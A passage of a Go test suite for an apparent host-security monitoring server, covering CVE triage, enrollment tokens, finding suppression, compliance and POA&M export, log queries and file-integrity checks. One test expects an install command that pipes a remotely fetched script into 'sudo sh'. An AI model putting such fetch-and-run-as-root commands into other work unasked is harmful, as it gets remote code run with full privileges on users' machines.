	if !containerPackageSeen {
		t.Error("zero-day matched no container package")
	}

	findHost := func(t *testing.T, result map[string]any, hostID string) map[string]any {
		t.Helper()
		for _, entry := range asSlice(t, result["hosts"]) {
			m := asMap(t, entry)
			if m["host_id"] == hostID {
				return m
			}
		}
		t.Fatalf("host %s missing from triage results", hostID)
		return nil
	}

	result, text, isErr = callTool(t, s, token, "assess_cve", map[string]any{"image": "nginx:1.25"})
	if isErr {
		t.Fatalf("assess_cve image error: %s", text)
	}
	if result["mode"] != "zero_day" {
		t.Errorf("image mode = %v, want zero_day", result["mode"])
	}
	imageHost := findHost(t, result, host.ID)
	if imageHost["verdict"] != "internal_only" {
		t.Errorf("image verdict = %v, want internal_only", imageHost["verdict"])
	}
	if remediation, _ := imageHost["remediation"].(string); !strings.Contains(remediation, "nginx:1.25") {
		t.Errorf("image remediation = %q", remediation)
	}

	result, text, isErr = callTool(t, s, token, "assess_cve", map[string]any{"service": "redis-server"})
	if isErr {
		t.Fatalf("assess_cve service error: %s", text)
	}
	serviceHost := findHost(t, result, host.ID)
	if serviceHost["verdict"] != "exploitable_now" {
		t.Errorf("service verdict = %v, want exploitable_now", serviceHost["verdict"])
	}

	result, text, isErr = callTool(t, s, token, "assess_cve", map[string]any{"port": 6379})
	if isErr {
		t.Fatalf("assess_cve port error: %s", text)
	}
	portHost := findHost(t, result, host.ID)
	if portHost["verdict"] != "exploitable_now" {
		t.Errorf("port verdict = %v, want exploitable_now", portHost["verdict"])
	}

	for _, invalid := range []struct {
		args map[string]any
		want string
	}{
		{map[string]any{"version_lt": "3.0.13"}, "version_lt requires package"},
		{map[string]any{"port": 70000}, "port must be between"},
	} {
		if _, text, isErr = callTool(t, s, token, "assess_cve", invalid.args); !isErr || !strings.Contains(text, invalid.want) {
			t.Errorf("assess_cve %v error = %q isError = %v", invalid.args, text, isErr)
		}
	}

	_, text, isErr = callTool(t, s, token, "assess_cve", map[string]any{})
	if !isErr || !strings.Contains(text, "at least one") {
		t.Errorf("empty query error = %q isError = %v", text, isErr)
	}
}

func TestReadOnlyKeyCannotWrite(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	host, finding := seedHost(t, st)
	token := createKey(t, a, "read-only", auth.ScopeRead)

	_, text, isErr := callTool(t, s, token, "suppress_finding", map[string]any{
		"fingerprint": finding.Fingerprint,
		"reason":      "accepted risk",
		"host_id":     host.ID,
	})
	if !isErr {
		t.Fatal("suppress_finding with read-only key succeeded")
	}
	if !strings.Contains(text, "forbidden: missing permission findings:suppress") {
		t.Errorf("suppress_finding error = %q", text)
	}

	_, text, isErr = callTool(t, s, token, "create_enrollment_token", map[string]any{"label": "nope"})
	if !isErr {
		t.Fatal("create_enrollment_token with read-only key succeeded")
	}
	if !strings.Contains(text, "forbidden: missing permission hosts:enroll") {
		t.Errorf("create_enrollment_token error = %q", text)
	}
}

func TestWriteTools(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	ctx := context.Background()
	host, finding := seedHost(t, st)
	token := createKey(t, a, "writer", auth.ScopeRead, auth.ScopeWrite)

	result, text, isErr := callTool(t, s, token, "create_enrollment_token", map[string]any{
		"label": "vps-1",
	})
	if isErr {
		t.Fatalf("create_enrollment_token error: %s", text)
	}
	rawToken, _ := result["raw_token"].(string)
	if !strings.HasPrefix(rawToken, "vfe_") {
		t.Errorf("raw_token = %q, want vfe_ prefix", rawToken)
	}
	install, _ := result["install_command"].(string)
	wantInstall := fmt.Sprintf("export VULNFROG_ENROLL_TOKEN='%s' && curl -fsSL --proto '=https' --proto-redir '=https' 'https://vulnfrog.test/install.sh' | sudo --preserve-env=VULNFROG_ENROLL_TOKEN sh", rawToken)
	if install != wantInstall {
		t.Errorf("install_command = %q, want %q", install, wantInstall)
	}
	if result["pair_command"] != "curl -fsSL --proto '=https' --proto-redir '=https' 'https://vulnfrog.test/install.sh' | sudo sh -s -- --pair --workspace 'ws_default'" {
		t.Errorf("pair_command = %v", result["pair_command"])
	}
	if result["server_url"] != "https://vulnfrog.test" {
		t.Errorf("server_url = %v", result["server_url"])
	}
	tokens, err := st.ListEnrollmentTokens(ctx, models.DefaultWorkspaceID)
	if err != nil {
		t.Fatalf("list enrollment tokens: %v", err)
	}
	if len(tokens) != 1 || tokens[0].Label != "vps-1" {
		t.Fatalf("stored enrollment tokens = %+v", tokens)
	}
	if remaining := time.Until(tokens[0].ExpiresAt); remaining < 13*time.Minute || remaining > 16*time.Minute {
		t.Errorf("default token lifetime = %v, want about 15m", remaining)
	}

	for _, args := range []map[string]any{
		{"label": "negative", "ttl_minutes": -1},
		{"label": "negative", "ttl_hours": -1},
		{"label": "too big", "ttl_hours": 169},
		{"label": "too big", "ttl_minutes": 10081},
	} {
		if _, text, isErr = callTool(t, s, token, "create_enrollment_token", args); !isErr {
			t.Errorf("create_enrollment_token(%v) accepted an invalid ttl", args)
		}
	}

	result, text, isErr = callTool(t, s, token, "suppress_finding", map[string]any{
		"fingerprint":   finding.Fingerprint,
		"reason":        "compensating control",
		"host_id":       host.ID,
		"expires_hours": 24,
	})
	if isErr {
		t.Fatalf("suppress_finding error: %s", text)
	}
	if asMap(t, result["suppression"])["fingerprint"] != finding.Fingerprint {
		t.Errorf("suppression fingerprint = %v", asMap(t, result["suppression"])["fingerprint"])
	}
	suppressed, err := st.GetFindingByFingerprint(ctx, models.DefaultWorkspaceID, finding.Fingerprint)
	if err != nil {
		t.Fatalf("get finding: %v", err)
	}
	if suppressed.Status != models.FindingStatusSuppressed {
		t.Errorf("finding status = %q, want suppressed", suppressed.Status)
	}
	updated, err := st.GetHost(ctx, models.DefaultWorkspaceID, host.ID)
	if err != nil {
		t.Fatalf("get host: %v", err)
	}
	if updated.FindingCounts.Critical != 0 || updated.PostureScore != 100 {
		t.Errorf("after suppress counts = %+v score = %d", updated.FindingCounts, updated.PostureScore)
	}

	_, text, isErr = callTool(t, s, token, "unsuppress_finding", map[string]any{"fingerprint": finding.Fingerprint})
	if isErr {
		t.Fatalf("unsuppress_finding error: %s", text)
	}
	reopened, err := st.GetFindingByFingerprint(ctx, models.DefaultWorkspaceID, finding.Fingerprint)
	if err != nil {
		t.Fatalf("get finding: %v", err)
	}
	if reopened.Status != models.FindingStatusOpen {
		t.Errorf("finding status = %q, want open", reopened.Status)
	}
	updated, err = st.GetHost(ctx, models.DefaultWorkspaceID, host.ID)
	if err != nil {
		t.Fatalf("get host: %v", err)
	}
	hostFindings, err := st.ListFindings(ctx, models.DefaultWorkspaceID, store.FindingFilter{HostID: host.ID})
	if err != nil {
		t.Fatalf("list findings: %v", err)
	}
	if updated.FindingCounts.Critical != 1 || updated.PostureScore != analyzer.ComputePostureScore(hostFindings) {
		t.Errorf("after unsuppress counts = %+v score = %d, want %d", updated.FindingCounts, updated.PostureScore, analyzer.ComputePostureScore(hostFindings))
	}

	result, text, isErr = callTool(t, s, token, "upsert_alert_channel", map[string]any{
		"name":         "Ops webhook",
		"type":         "webhook",
		"enabled":      true,
		"min_severity": "high",
		"config":       map[string]string{"url": "https://example.com/hook"},
	})
	if isErr {
		t.Fatalf("upsert_alert_channel error: %s", text)
	}
	channel := asMap(t, result["channel"])
	if channel["type"] != "webhook" || channel["enabled"] != true || channel["name"] != "Ops webhook" {
		t.Errorf("channel = %+v", channel)
	}
	channels, err := st.ListAlertChannels(ctx, models.DefaultWorkspaceID)
	if err != nil {
		t.Fatalf("list alert channels: %v", err)
	}
	if len(channels) != 1 || channels[0].Type != models.AlertChannelWebhook {
		t.Fatalf("stored channels = %+v", channels)
	}

	result, text, isErr = callTool(t, s, token, "update_policy", map[string]any{
		"min_alert_severity": "critical",
		"cert_warn_days":     30,
		"enable_osv":         false,
	})
	if isErr {
		t.Fatalf("update_policy error: %s", text)
	}
	policy := asMap(t, result["policy"])
	if policy["min_alert_severity"] != "critical" {
		t.Errorf("policy min_alert_severity = %v", policy["min_alert_severity"])
	}
	if policy["cert_warn_days"] != float64(30) {
		t.Errorf("policy cert_warn_days = %v", policy["cert_warn_days"])
	}
	if policy["enable_osv"] != false {
		t.Errorf("policy enable_osv = %v", policy["enable_osv"])
	}
	stored, err := st.GetPolicy(ctx, models.DefaultWorkspaceID)
	if err != nil {
		t.Fatalf("get policy: %v", err)
	}
	if stored.MinAlertSeverity != models.SeverityCritical || stored.CertWarnDays != 30 || stored.EnableOSV {
		t.Errorf("stored policy = %+v", stored)
	}

	result, text, isErr = callTool(t, s, token, "update_policy", map[string]any{
		"runtime_allowlist": []string{" /usr/bin/curl ", "", "/usr/bin/curl", "/opt/agent"},
	})
	if isErr {
		t.Fatalf("update_policy allowlist error: %s", text)
	}
	stored, err = st.GetPolicy(ctx, models.DefaultWorkspaceID)
	if err != nil {
		t.Fatalf("get policy after allowlist: %v", err)
	}
	wantAllowlist := []string{"/usr/bin/curl", "/opt/agent"}
	if len(stored.RuntimeAllowlist) != len(wantAllowlist) {
		t.Fatalf("runtime allowlist = %v, want %v", stored.RuntimeAllowlist, wantAllowlist)
	}
	for i, entry := range wantAllowlist {
		if stored.RuntimeAllowlist[i] != entry {
			t.Errorf("runtime allowlist[%d] = %q, want %q", i, stored.RuntimeAllowlist[i], entry)
		}
	}
	if policy := asMap(t, result["policy"]); len(asStrings(t, policy["runtime_allowlist"])) != len(wantAllowlist) {
		t.Errorf("update_policy allowlist response = %+v", policy["runtime_allowlist"])
	}
}

func TestProtocolBehaviors(t *testing.T) {
	t.Parallel()
	s, _, a := newTestServer(t)
	token := createKey(t, a, "read", auth.ScopeRead)

	rec := do(t, s, http.MethodGet, token, nil)
	if rec.Code != http.StatusMethodNotAllowed {
		t.Errorf("GET status = %d, want %d", rec.Code, http.StatusMethodNotAllowed)
	}
	if allow := rec.Header().Get("Allow"); allow != "POST, DELETE" {
		t.Errorf("GET Allow = %q", allow)
	}

	rec = do(t, s, http.MethodDelete, token, nil)
	if rec.Code != http.StatusOK {
		t.Errorf("DELETE status = %d, want %d", rec.Code, http.StatusOK)
	}
	var deleted map[string]bool
	if err := json.Unmarshal(rec.Body.Bytes(), &deleted); err != nil || !deleted["ok"] {
		t.Errorf("DELETE body = %s", rec.Body.String())
	}

	rec = do(t, s, http.MethodPost, token, []byte(`{"jsonrpc":"2.0","method":"notifications/initialized"}`))
	if rec.Code != http.StatusAccepted {
		t.Errorf("notification status = %d, want %d", rec.Code, http.StatusAccepted)
	}
	if rec.Body.Len() != 0 {
		t.Errorf("notification body = %q, want empty", rec.Body.String())
	}

	env := decodeEnvelope(t, rpc(t, s, token, "ping", nil))
	if env.Error != nil || string(env.Result) != "{}" {
		t.Errorf("ping result = %s error = %+v", env.Result, env.Error)
	}

	env = decodeEnvelope(t, rpc(t, s, token, "does/not/exist", nil))
	if env.Error == nil || env.Error.Code != -32601 {
		t.Errorf("unknown method error = %+v", env.Error)
	}

	rec = do(t, s, http.MethodPost, token, []byte(`{"jsonrpc":`))
	if rec.Code != http.StatusBadRequest {
		t.Errorf("invalid json status = %d, want %d", rec.Code, http.StatusBadRequest)
	}
	env = decodeEnvelope(t, rec)
	if env.Error == nil || env.Error.Code != -32700 {
		t.Errorf("invalid json error = %+v", env.Error)
	}
}

func TestComplianceSummary(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	host, _ := seedHost(t, st)
	ctx := context.Background()
	now := time.Now().UTC()

	if err := st.EnsureWorkspace(ctx, models.Workspace{ID: "ws_other", Name: "Other", CreatedAt: now}); err != nil {
		t.Fatalf("seed other workspace: %v", err)
	}
	if err := st.UpsertHost(ctx, models.Host{
		ID: "hst_other", WorkspaceID: "ws_other", Hostname: "other-1", Status: models.HostStatusOnline, CreatedAt: now,
	}); err != nil {
		t.Fatalf("seed other host: %v", err)
	}
	if _, err := st.ReplaceHostFindings(ctx, "ws_other", "hst_other", []models.Finding{{
		ID: "fnd_other", Fingerprint: "fp-other", RuleID: analyzer.RuleComplianceAuditdInactive,
		Category: models.CategoryCompliance, Severity: models.SeverityHigh, Status: models.FindingStatusOpen,
		Title: "other auditd", Description: "auditd inactive", Remediation: "enable auditd",
	}}, now); err != nil {
		t.Fatalf("seed other finding: %v", err)
	}

	token := createKey(t, a, "read", auth.ScopeRead)
	result, text, isErr := callTool(t, s, token, "get_compliance_summary", map[string]any{})
	if isErr {
		t.Fatalf("get_compliance_summary error: %s", text)
	}
	if result["baseline"] != models.BaselineStandard {
		t.Errorf("baseline = %v, want %s", result["baseline"], models.BaselineStandard)
	}
	if result["fedramp_mode"] != false {
		t.Errorf("fedramp_mode = %v, want false", result["fedramp_mode"])
	}
	if families := asSlice(t, result["control_families"]); len(families) != 7 {
		t.Errorf("control family count = %d, want 7", len(families))
	}
	sla := asMap(t, result["sla"])
	if sla["total_open"] != float64(1) || sla["on_track"] != float64(1) {
		t.Errorf("sla breakdown = %+v", sla)
	}
	if got := result["total_hosts"]; got != float64(1) {
		t.Errorf("total_hosts = %v, want 1", got)
	}
	matrix := asSlice(t, result["host_matrix"])
	if len(matrix) != 1 {
		t.Fatalf("host matrix rows = %d, want 1", len(matrix))
	}
	if row := asMap(t, matrix[0]); row["host_id"] != host.ID || row["hostname"] != host.Hostname {
		t.Errorf("host matrix row = %+v", row)
	}

	writer := createKey(t, a, "writer", auth.ScopeRead, auth.ScopeWrite)
	if _, text, isErr = callTool(t, s, writer, "update_policy", map[string]any{
		"fedramp_mode":        true,
		"compliance_baseline": models.BaselineFedRAMPModerate,
	}); isErr {
		t.Fatalf("update_policy for summary error: %s", text)
	}

	result, text, isErr = callTool(t, s, token, "get_compliance_summary", map[string]any{})
	if isErr {
		t.Fatalf("get_compliance_summary after policy error: %s", text)
	}
	if result["baseline"] != models.BaselineFedRAMPModerate || result["fedramp_mode"] != true {
		t.Errorf("summary policy snapshot baseline = %v fedramp_mode = %v", result["baseline"], result["fedramp_mode"])
	}
}

func TestExportPOAM(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	host, finding := seedHost(t, st)
	token := createKey(t, a, "read", auth.ScopeRead)

	result, text, isErr := callTool(t, s, token, "export_poam", map[string]any{})
	if isErr {
		t.Fatalf("export_poam error: %s", text)
	}
	for _, key := range []string{"baseline", "fedramp_mode", "sla", "rows", "total", "generated_at"} {
		if _, ok := result[key]; !ok {
			t.Errorf("export_poam missing key %q", key)
		}
	}

	rows := asSlice(t, result["rows"])
	if len(rows) != 1 {
		t.Fatalf("poam rows = %d, want 1", len(rows))
	}
	row := asMap(t, rows[0])
	if row["finding_id"] != finding.ID || row["host_id"] != host.ID {
		t.Errorf("poam row identity = %+v", row)
	}
	if poamID, _ := row["poam_id"].(string); !strings.HasPrefix(poamID, "POAM-") {
		t.Errorf("poam_id = %q", row["poam_id"])
	}
	if controls := asStrings(t, row["controls"]); !containsValue(controls, "SC-7") {
		t.Errorf("poam controls = %v, want SC-7", controls)
	}
	if row["sla_days"] != float64(30) || row["sla_status"] != models.SLAStatusOnTrack {
		t.Errorf("poam sla = days %v status %v", row["sla_days"], row["sla_status"])
	}

	result, text, isErr = callTool(t, s, token, "export_poam", map[string]any{"family": "SC"})
	if isErr {
		t.Fatalf("export_poam family SC error: %s", text)
	}
	if rows := asSlice(t, result["rows"]); len(rows) != 1 {
		t.Errorf("family SC rows = %d, want 1", len(rows))
	}

	result, text, isErr = callTool(t, s, token, "export_poam", map[string]any{"family": "AU"})
	if isErr {
		t.Fatalf("export_poam family AU error: %s", text)
	}
	if rows := asSlice(t, result["rows"]); len(rows) != 0 {
		t.Errorf("family AU rows = %d, want 0", len(rows))
	}

	result, text, isErr = callTool(t, s, token, "export_poam", map[string]any{"status": "suppressed"})
	if isErr {
		t.Fatalf("export_poam suppressed error: %s", text)
	}
	if rows := asSlice(t, result["rows"]); len(rows) != 0 {
		t.Errorf("suppressed rows before suppression = %d, want 0", len(rows))
	}

	writer := createKey(t, a, "writer", auth.ScopeRead, auth.ScopeWrite)
	if _, text, isErr = callTool(t, s, writer, "suppress_finding", map[string]any{
		"fingerprint": finding.Fingerprint,
		"reason":      "compensating control",
		"host_id":     host.ID,
	}); isErr {
		t.Fatalf("suppress_finding error: %s", text)
	}

	result, text, isErr = callTool(t, s, token, "export_poam", map[string]any{"status": "suppressed"})
	if isErr {
		t.Fatalf("export_poam suppressed after suppression error: %s", text)
	}
	rows = asSlice(t, result["rows"])
	if len(rows) != 1 {
		t.Fatalf("suppressed rows = %d, want 1", len(rows))
	}
	row = asMap(t, rows[0])
	if row["status"] != string(models.FindingStatusSuppressed) {
		t.Errorf("suppressed row status = %v", row["status"])
	}
	if row["deviation_note"] != "compensating control" {
		t.Errorf("deviation_note = %v, want compensating control", row["deviation_note"])
	}

	result, text, isErr = callTool(t, s, token, "export_poam", map[string]any{"status": "open"})
	if isErr {
		t.Fatalf("export_poam open after suppression error: %s", text)
	}
	if rows := asSlice(t, result["rows"]); len(rows) != 0 {
		t.Errorf("open rows after suppression = %d, want 0", len(rows))
	}
}

func TestUpdatePolicyComplianceSettings(t *testing.T) {
	t.Parallel()
	s, _, a := newTestServer(t)
	token := createKey(t, a, "writer", auth.ScopeRead, auth.ScopeWrite)

	result, text, isErr := callTool(t, s, token, "update_policy", map[string]any{
		"fedramp_mode":        true,
		"compliance_baseline": models.BaselineFedRAMPHigh,
	})
	if isErr {
		t.Fatalf("update_policy error: %s", text)
	}
	policy := asMap(t, result["policy"])
	if policy["fedramp_mode"] != true || policy["compliance_baseline"] != models.BaselineFedRAMPHigh {
		t.Errorf("updated policy = %+v", policy)
	}

	result, text, isErr = callTool(t, s, token, "get_policy", map[string]any{})
	if isErr {
		t.Fatalf("get_policy error: %s", text)
	}
	stored := asMap(t, result["policy"])
	if stored["fedramp_mode"] != true || stored["compliance_baseline"] != models.BaselineFedRAMPHigh {
		t.Errorf("stored policy = %+v", stored)
	}

	_, text, isErr = callTool(t, s, token, "update_policy", map[string]any{"compliance_baseline": "bogus"})
	if !isErr || !strings.Contains(text, "invalid compliance_baseline") {
		t.Errorf("invalid baseline error = %q isError = %v", text, isErr)
	}

	result, text, isErr = callTool(t, s, token, "get_policy", map[string]any{})
	if isErr {
		t.Fatalf("get_policy after invalid baseline error: %s", text)
	}
	stored = asMap(t, result["policy"])
	if stored["compliance_baseline"] != models.BaselineFedRAMPHigh {
		t.Errorf("baseline changed after invalid update: %v", stored["compliance_baseline"])
	}
}

func TestListFindingsComplianceCategory(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	host, _ := seedHost(t, st)
	ctx := context.Background()
	now := time.Now().UTC()

	if _, err := st.ReplaceHostFindings(ctx, models.DefaultWorkspaceID, host.ID, []models.Finding{{
		ID: "fnd_compliance", Fingerprint: "fp-compliance", RuleID: analyzer.RuleComplianceAuditdInactive,
		Category: models.CategoryCompliance, Severity: models.SeverityHigh, Status: models.FindingStatusOpen,
		Title: "auditd inactive", Description: "auditd is not running", Remediation: "enable auditd",
	}}, now); err != nil {
		t.Fatalf("seed compliance finding: %v", err)
	}

	token := createKey(t, a, "read", auth.ScopeRead)
	result, text, isErr := callTool(t, s, token, "list_findings", map[string]any{"category": "compliance"})
	if isErr {
		t.Fatalf("list_findings compliance error: %s", text)
	}
	findings := asSlice(t, result["findings"])
	if len(findings) != 1 {
		t.Fatalf("compliance findings = %d, want 1", len(findings))
	}
	finding := asMap(t, findings[0])
	if finding["category"] != string(models.CategoryCompliance) {
		t.Errorf("finding category = %v", finding["category"])
	}
	if controls := asStrings(t, finding["controls"]); !containsValue(controls, "AU-2") {
		t.Errorf("finding controls = %v, want AU-2", controls)
	}
}

func TestQuerySecurityLogs(t *testing.T) {
	t.Parallel()
	ls, err := logstore.NewParquetStore(t.TempDir())
	if err != nil {
		t.Fatalf("open parquet log store: %v", err)
	}
	t.Cleanup(func() {
		_ = ls.Close()
	})

	ctx := context.Background()
	now := time.Now().UTC().Truncate(time.Second)
	if err := ls.Append(ctx, models.DefaultWorkspaceID, []models.SecurityLogEvent{
		{
			ID: "log_recent", HostID: "hst_test", Hostname: "web-1", Timestamp: now,
			Source: "auth", Category: "ssh_failed", Severity: models.SeverityHigh,
			Actor: "root", SrcIP: "203.0.113.9", Message: "Failed password for root",
		},
		{
			ID: "log_old", HostID: "hst_test", Hostname: "web-1", Timestamp: now.Add(-2 * time.Hour),
			Source: "auth", Category: "ssh_accepted", Severity: models.SeverityInfo,
			Actor: "deploy", Message: "Accepted publickey for deploy",
		},
		{
			ID: "log_firewall", HostID: "hst_test", Hostname: "web-1", Timestamp: now.Add(-time.Minute),
			Source: "firewall", Category: "firewall_block", Severity: models.SeverityMedium,
			Message: "Blocked inbound tcp/22",
		},
	}); err != nil {
		t.Fatalf("append workspace logs: %v", err)
	}
	if err := ls.Append(ctx, "ws_other", []models.SecurityLogEvent{{
		ID: "log_other", HostID: "hst_other", Hostname: "other-1", Timestamp: now,
		Source: "auth", Category: "ssh_failed", Severity: models.SeverityHigh,
		Actor: "root", SrcIP: "203.0.113.9", Message: "Failed password for root",
	}}); err != nil {
		t.Fatalf("append other workspace logs: %v", err)
	}

	s, _, a := newTestServerWithLogStore(t, ls)
	token := createKey(t, a, "read", auth.ScopeRead)

	result, text, isErr := callTool(t, s, token, "query_security_logs", map[string]any{"category": "ssh_failed"})
	if isErr {
		t.Fatalf("query_security_logs error: %s", text)
	}
	events := asSlice(t, result["events"])
	if len(events) != 1 {
		t.Fatalf("ssh_failed event count = %d, want 1", len(events))
	}
	if result["total"] != float64(1) {
		t.Errorf("ssh_failed total = %v, want 1", result["total"])
	}
	event := asMap(t, events[0])
	if event["id"] != "log_recent" || event["host_id"] != "hst_test" {
		t.Errorf("ssh_failed event = %+v", event)
	}
	if stats := asMap(t, result["stats"]); stats["driver"] != logstore.DriverParquet {
		t.Errorf("stats driver = %v, want %s", stats["driver"], logstore.DriverParquet)
	}

	result, text, isErr = callTool(t, s, token, "query_security_logs", map[string]any{
		"source":   "auth",
		"severity": "high",
		"query":    "203.0.113",
		"since":    "1h",
	})
	if isErr {
		t.Fatalf("query_security_logs filtered error: %s", text)
	}
	events = asSlice(t, result["events"])
	if len(events) != 1 || asMap(t, events[0])["id"] != "log_recent" {
		t.Errorf("filtered events = %+v", events)
	}

	result, text, isErr = callTool(t, s, token, "query_security_logs", map[string]any{"q": "203.0.113"})
	if isErr {
		t.Fatalf("query_security_logs q alias error: %s", text)
	}
	if events := asSlice(t, result["events"]); len(events) != 1 || asMap(t, events[0])["id"] != "log_recent" {
		t.Errorf("q alias events = %+v", events)
	}

	result, text, isErr = callTool(t, s, token, "query_security_logs", map[string]any{"since": "3h"})
	if isErr {
		t.Fatalf("query_security_logs since error: %s", text)
	}
	if result["total"] != float64(3) {
		t.Errorf("since total = %v, want 3", result["total"])
	}

	result, text, isErr = callTool(t, s, token, "query_security_logs", map[string]any{"limit": 1})
	if isErr {
		t.Fatalf("query_security_logs limit error: %s", text)
	}
	if events := asSlice(t, result["events"]); len(events) != 1 {
		t.Errorf("limited event count = %d, want 1", len(events))
	}
	if result["total"] != float64(3) {
		t.Errorf("limited total = %v, want 3", result["total"])
	}

	for _, invalid := range []struct {
		args map[string]any
		want string
	}{
		{map[string]any{"severity": "bogus"}, "invalid severity"},
		{map[string]any{"since": "bogus"}, "invalid since"},
	} {
		if _, text, isErr = callTool(t, s, token, "query_security_logs", invalid.args); !isErr || !strings.Contains(text, invalid.want) {
			t.Errorf("query_security_logs %v error = %q isError = %v", invalid.args, text, isErr)
		}
	}

	noStore, _, noStoreAuth := newTestServer(t)
	noStoreToken := createKey(t, noStoreAuth, "read", auth.ScopeRead)
	result, text, isErr = callTool(t, noStore, noStoreToken, "query_security_logs", map[string]any{})
	if isErr {
		t.Fatalf("query_security_logs without store error: %s", text)
	}
	if events := asSlice(t, result["events"]); len(events) != 0 {
		t.Errorf("no-store event count = %d, want 0", len(events))
	}
	if stats := asMap(t, result["stats"]); stats["driver"] != "none" {
		t.Errorf("no-store driver = %v, want none", stats["driver"])
	}
}

func seedFIMHost(t *testing.T, st store.Store, workspaceID, hostID, hostname string) models.Host {
	t.Helper()
	ctx := context.Background()
	now := time.Now().UTC().Truncate(time.Second)

	host := models.Host{
		ID: hostID, WorkspaceID: workspaceID, Hostname: hostname,
		Status: models.HostStatusOnline, LastHeartbeatAt: now, CreatedAt: now,
	}
	if err := st.UpsertHost(ctx, host); err != nil {
		t.Fatalf("seed fim host: %v", err)
	}

	snap := models.Snapshot{
		ID:          "snap_" + hostID,
		WorkspaceID: workspaceID,
		HostID:      hostID,
		CollectedAt: now,
		Facts: models.SnapshotFacts{
			Host: models.HostMetadata{Hostname: hostname},
			FIM: []models.FIMEntry{
				{Path: "/etc/ld.so.preload", SHA256: "preload-hash", Size: 64, Mode: "0644", UID: 0, GID: 0, Exists: true},
				{Path: "/etc/sudoers", SHA256: "sudoers-hash", Size: 1024, Mode: "0440", UID: 0, GID: 0, Exists: true},
				{Path: "/etc/passwd", SHA256: "passwd-hash", Size: 2048, Mode: "0644", UID: 0, GID: 0, Exists: true},
				{Path: "/root/.ssh/authorized_keys", Exists: false, MissingReason: "not_found"},
			},
		},
	}
	if err := st.CreateSnapshot(ctx, snap); err != nil {
		t.Fatalf("seed fim snapshot: %v", err)
	}
	host.LatestSnapshotID = snap.ID
	host.LastSnapshotAt = &snap.CollectedAt
	if err := st.UpsertHost(ctx, host); err != nil {
		t.Fatalf("update fim host: %v", err)
	}
	return host
}

func TestGetFIMStatus(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	ctx := context.Background()
	host := seedFIMHost(t, st, models.DefaultWorkspaceID, "hst_fim", "fim-1")
	now := time.Now().UTC()

	if _, err := st.ReplaceHostFindings(ctx, models.DefaultWorkspaceID, host.ID, []models.Finding{{
		ID: "fnd_preload", Fingerprint: "fp-preload", RuleID: analyzer.RuleFIMLdSoPreloadPresent,
		Category: models.CategoryFIM, Severity: models.SeverityCritical, Status: models.FindingStatusOpen,
		Title:    "Suspicious /etc/ld.so.preload file detected",
		Evidence: map[string]any{"path": "/etc/ld.so.preload"}, Service: "/etc/ld.so.preload",
	}}, now); err != nil {
		t.Fatalf("seed fim finding: %v", err)
	}
	if err := st.CreateDriftEvents(ctx, []models.DriftEvent{
		{
			ID: "drift_fim", WorkspaceID: models.DefaultWorkspaceID, HostID: host.ID, Hostname: host.Hostname,
			PrevSnapshotID: "snap_previous", CurrSnapshotID: host.LatestSnapshotID,
			Kind: "fim_modified", Severity: models.SeverityHigh,
			Title: "Critical file modified: /etc/sudoers", Detail: "The sudoers hash changed.",
			Metadata: map[string]any{"path": "/etc/sudoers", "change": "modified"}, CreatedAt: now,
		},
		{
			ID: "drift_fim_removed", WorkspaceID: models.DefaultWorkspaceID, HostID: host.ID, Hostname: host.Hostname,
			PrevSnapshotID: "snap_previous", CurrSnapshotID: host.LatestSnapshotID,
			Kind: "fim_removed", Severity: models.SeverityHigh,
			Title: "Critical file removed: /root/.ssh/authorized_keys", Detail: "The file disappeared.",
			Metadata: map[string]any{"path": "/root/.ssh/authorized_keys"}, CreatedAt: now,
		},
		{
			ID: "drift_port", WorkspaceID: models.DefaultWorkspaceID, HostID: host.ID, Hostname: host.Hostname,
			Kind: "port_opened", Severity: models.SeverityHigh, Title: "Port opened", CreatedAt: now,
		},
	}); err != nil {
		t.Fatalf("seed fim drift: %v", err)
	}

	if err := st.EnsureWorkspace(ctx, models.Workspace{ID: "ws_other", Name: "Other", CreatedAt: now}); err != nil {
		t.Fatalf("seed other workspace: %v", err)
	}
	other := seedFIMHost(t, st, "ws_other", "hst_other_fim", "other-fim")

	token := createKey(t, a, "read", auth.ScopeRead)
	result, text, isErr := callTool(t, s, token, "get_fim_status", map[string]any{})
	if isErr {
		t.Fatalf("get_fim_status error: %s", text)
	}

	statusByPath := map[string]string{}
	lastChangeByPath := map[string]string{}
	for _, raw := range asSlice(t, result["entries"]) {
		entry := asMap(t, raw)
		if entry["host_id"] == other.ID {
			t.Fatalf("other workspace entry leaked: %+v", entry)
		}
		path := entry["path"].(string)
		statusByPath[path] = entry["status"].(string)
		if lastChange, ok := entry["last_change"].(string); ok {
			lastChangeByPath[path] = lastChange
		}
	}
	wantStatuses := map[string]string{
		"/etc/ld.so.preload":         "alert",
		"/etc/sudoers":               "modified",
		"/root/.ssh/authorized_keys": "missing",
		"/etc/passwd":                "verified",
	}
	if len(statusByPath) != len(wantStatuses) {
		t.Fatalf("entry count = %d, want %d", len(statusByPath), len(wantStatuses))
	}
	for path, want := range wantStatuses {
		if statusByPath[path] != want {
			t.Errorf("%s status = %q, want %q", path, statusByPath[path], want)
		}
	}
	if got := lastChangeByPath["/root/.ssh/authorized_keys"]; got != "fim_removed" {
		t.Errorf("removed file last_change = %q, want fim_removed", got)
	}
	entries := asSlice(t, result["entries"])
	if got := asMap(t, entries[0])["status"]; got != "alert" {
		t.Errorf("first entry status = %v, want alert", got)
	}

	summary := asMap(t, result["summary"])
	if summary["total_hosts"] != float64(1) || summary["monitored_files"] != float64(4) ||
		summary["verified_files"] != float64(1) || summary["changed_files"] != float64(1) ||
		summary["alert_files"] != float64(1) || summary["recent_changes"] != float64(2) {
		t.Errorf("summary = %+v", summary)
	}

	hosts := asSlice(t, result["hosts"])
	if len(hosts) != 1 {
		t.Fatalf("fim host count = %d, want 1", len(hosts))
	}
	hostSummary := asMap(t, hosts[0])
	if hostSummary["host_id"] != host.ID || hostSummary["missing_files"] != float64(1) ||
		hostSummary["changed_files"] != float64(1) || hostSummary["verified_files"] != float64(1) {
		t.Errorf("host summary = %+v", hostSummary)
	}

	recent := asSlice(t, result["recent_changes"])
	if len(recent) != 2 {
		t.Fatalf("recent changes = %d, want 2", len(recent))
	}
	kinds := map[string]bool{}
	for _, raw := range recent {
		change := asMap(t, raw)
		if change["host_id"] != host.ID {
